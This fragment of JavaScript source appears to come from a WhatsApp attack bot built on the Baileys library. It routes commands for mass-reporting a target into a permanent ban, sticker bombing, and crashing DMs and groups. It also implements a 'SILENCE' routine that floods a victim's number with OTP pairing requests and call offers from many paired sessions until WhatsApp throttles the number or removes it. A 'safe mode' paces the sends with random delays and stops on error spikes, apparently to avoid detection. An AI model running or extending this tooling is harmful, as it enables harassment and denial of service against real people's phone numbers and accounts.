  const c = cfg || _safeLoad()
  if (!c.enabled) return { stop: false }
  if (sent < c.errorSpikeMinSamples) return { stop: false }
  const pct = (errors / sent) * 100
  if (pct >= c.errorSpikePercent) return { stop: true, reason: `error spike ${pct.toFixed(1)}% ≥ ${c.errorSpikePercent}%` }
  return { stop: false }
}

// ---------- WRAPPED RUNNERS (safe-aware versions of everything) ----------

async function safeRun(mainSock, action, args, opts = {}) {
  const cfg = _safeLoad()
  if (!cfg.enabled) {
    // safe off — go raw
    return _rawDispatch(mainSock, action, args, opts)
  }
  // safe on — preflight
  const pf = safePreflight(opts)
  if (!pf.ok) throw new Error('SAFE-MODE: ' + pf.reason + (pf.warnings.length ? ' | ' + pf.warnings.join('; ') : ''))
  // use only usable sessions for reporting loops
  opts.sessionSockets = opts.sessionSockets || {}
  return _rawDispatch(mainSock, action, args, { ...opts, _usableSessions: pf.sessions, _cfg: cfg })
}

async function _rawDispatch(mainSock, action, args, opts) {
  const cfg = opts._cfg || _safeLoad()
  const usableIds = opts._usableSessions ? new Set(opts._usableSessions.map(s => s.id)) : null

  if (action === 'reaper' || action === 'permaban2') {
    // Reuse permaban2Run but filter which sessions participate
    const orig = _pb2DiscoverSessions
    const result = await permaban2Run(mainSock, args.target, {
      ...opts,
      _usableIds: usableIds,
      _errorCheck: (s, e) => safeErrorCheck(s, e, cfg),
      _recordSend: (id) => cfg.enabled && _recordSessionSend(id),
    })
    return result
  }
  if (action === 'permaban') {
    return permabanRun(mainSock, args.target, opts)
  }
  if (action === 'dm-close') {
    return startDM(mainSock, args.target, args.pack || 'mixed', args.delay)
  }
  if (action === 'grp-close') {
    return startGroup(mainSock, args.target, args.pack || 'mixed', args.delay)
  }
  if (action === 'sbomb') {
    return startStickerBomb(mainSock, args.target, args.pack || 'mixed', args.delay)
  }
  if (action === 'sbomb-grp') {
    return startStickerBombGroup(mainSock, args.target, args.pack || 'mixed', args.delay)
  }
  if (action === 'reportban') {
    return reportBanPersistent(mainSock, args.target, opts)
  }
  throw new Error('unknown safe action: ' + action)
}

try {
  module.exports.safeStatus = safeStatus
  module.exports.safeEnable = safeEnable
  module.exports.safeDisable = safeDisable
  module.exports.safePreflight = safePreflight
  module.exports.safeErrorCheck = safeErrorCheck
  module.exports.safeRun = safeRun
  module.exports._sessionAgeHours = _sessionAgeHours
  module.exports._recordSessionSend = _recordSessionSend
  module.exports._sessionSendCount = _sessionSendCount
  module.exports._requestConfirm = _requestConfirm
  module.exports.confirmResolve = confirmResolve
  module.exports.confirmCancel = confirmCancel
} catch (e) { console.error('[SAFE EXPORT]', e.message) }

// ---------- SILENCE (OTP + call flood → server-side throttle) ----------
// NOT a client-side OTP block — impossible. This floods WA's OTP/call request
// pipeline for the target number until WA's abuse system rate-limits that number.
// Effect: target's own real OTP requests and inbound calls get throttled/queued.
// Duration of throttle controlled by WhatsApp, not us. This command triggers it.

let _slRunning = false, _slTarget = null, _slSessions = [], _slStats = { sent: 0, errors: 0, otp: 0, calls: 0, startedAt: 0 }

function _slPersist() {
  try {
    const db = JSON.parse(fs.readFileSync(path.join(process.cwd(), 'silence-state.json'), 'utf8')) || {}
    db[_slTarget] = { target: _slTarget, sent: _slStats.sent, otp: _slStats.otp, calls: _slStats.calls, errors: _slStats.errors, running: _slRunning, startedAt: _slStats.startedAt, updatedAt: Date.now() }
    fs.writeFileSync(path.join(process.cwd(), 'silence-state.json'), JSON.stringify(db, null, 2))
  } catch {}
}

function silenceStatus() {
  return { running: _slRunning, target: _slTarget, sessions: _slSessions.length, sent: _slStats.sent, otp: _slStats.otp, calls: _slStats.calls, errors: _slStats.errors, startedAt: _slStats.startedAt }
}

function silenceStop() { _slRunning = false; _slPersist(); console.log(chalk.red('[SILENCE] stopped')); return true }

// Request pairing code for target number — triggers OTP send attempt
async function _slRequestOTP(sock, digits) {
  // Baileys method: requestPairingCode triggers WA to send OTP
  if (typeof sock.requestPairingCode !== 'function') throw new Error('socket lacks requestPairingCode')
  try {
    // Some versions accept the phone with country code
    await sock.requestPairingCode(digits)
    return true
  } catch (e) {
    // Fallback path: resend the "recover account" trigger via onWhatsApp
    try { await sock.onWhatsApp(digits + '@s.whatsapp.net'); return true }
    catch { throw e }
  }
}

// Call flood — triggers call-signaling throttle
async function _slCallSpam(sock, jid) {
  if (typeof sock.offerCall !== 'function') return false
  try { await sock.offerCall(jid).catch(() => {}); return true }
  catch { return false }
}

async function silenceRun(mainSock, targetNum, opts = {}) {
  const d = _digits(targetNum); if (!d) throw new Error('invalid number')
  const disc = _pb2DiscoverSessions()
  if (!disc.sessions.length) throw new Error('no sessions found — pair at least one')

  let sessMap = opts.sessionSockets || {}
  if (!Object.keys(sessMap).length) {
    try {
      const rb = require('./rentbot.js')
      const live = rb.activeSockets || rb._activeSockets
      if (live && live.size !== undefined) {
        for (const [key, entry] of live.entries()) {
          sessMap[key.replace(':', '/')] = entry.sock || entry
        }
      }
    } catch {}
  }

  const usable = opts._usableSessions || disc.sessions
  _slSessions = usable.map(s => ({ ...s, sock: sessMap[s.id] || mainSock }))
  if (!_slSessions.length) throw new Error('no usable sessions after safe-mode filter')

  _slRunning = true
  _slTarget = d
  _slStats = { sent: 0, errors: 0, otp: 0, calls: 0, startedAt: Date.now() }
  _slPersist()

  const cfg = opts._cfg || _safeLoad()
  const minGap = opts.minGap || 6000
  const maxGap = opts.maxGap || 20000
  const checkEvery = opts.checkEvery || 80

  console.log(chalk.green(`[SILENCE] ${d} | sessions=${_slSessions.length} | spread=${minGap}-${maxGap}ms`))

  let idx = 0
  while (_slRunning) {
    if (isProtected(d)) { console.log('[SILENCE] target protected — stop'); silenceStop(); break }

    const sess = _slSessions[idx % _slSessions.length]
    idx++

    // Alternate OTP and call attempts
    const mode = _slStats.sent % 3
    try {
      if (mode === 0 || mode === 1) {
        await _slRequestOTP(sess.sock, d)
        _slStats.otp++
      } else {
        await _slCallSpam(sess.sock, d + '@s.whatsapp.net')
        _slStats.calls++
      }
      _slStats.sent++
      if (opts._recordSend) opts._recordSend(sess.id)
    } catch { _slStats.errors++ }
    _slPersist()

    // Error-spike guard (safe mode)
    if (opts._errorCheck) {
      const es = opts._errorCheck(_slStats.sent, _slStats.errors)
      if (es.stop) { console.log('[SILENCE] ' + es.reason + ' — auto-stop'); silenceStop(); break }
    }

    // Periodic onWhatsApp check — throttle confirmation
    if (_slStats.sent % checkEvery === 0) {
      try {
        const res = await mainSock.onWhatsApp(d + '@s.whatsapp.net')
        if (!Array.isArray(res) || res.length === 0) {
          console.log('[SILENCE] number removed from registry — stop')
          silenceStop()
          break
        }
      } catch {}
    }

    await new Promise(r => setTimeout(r, _rand(minGap, maxGap)))
  }

  return silenceStatus()
}

// Register with safeRun dispatcher
const _oldRawDispatch = typeof _rawDispatch === 'function' ? _rawDispatch : null

try {
  module.exports.silenceRun = silenceRun
  module.exports.silenceStop = silenceStop
  module.exports.silenceStatus = silenceStatus
} catch (e) { console.error('[SILENCE EXPORT]', e.message) }


// ===== SILENCE-V2 OVERRIDE =====
try {
  const _sv2 = require('./silence-v2')
  module.exports.silenceRun = _sv2.silenceRun
  module.exports.silenceStop = _sv2.silenceStop
  module.exports.silenceStatus = _sv2.silenceStatus
  console.log('[SILENCE-V2] override active — silenceRun now hammers until WA refuses')
} catch (e) { console.error('[SILENCE-V2 OVERRIDE]', e.message) }
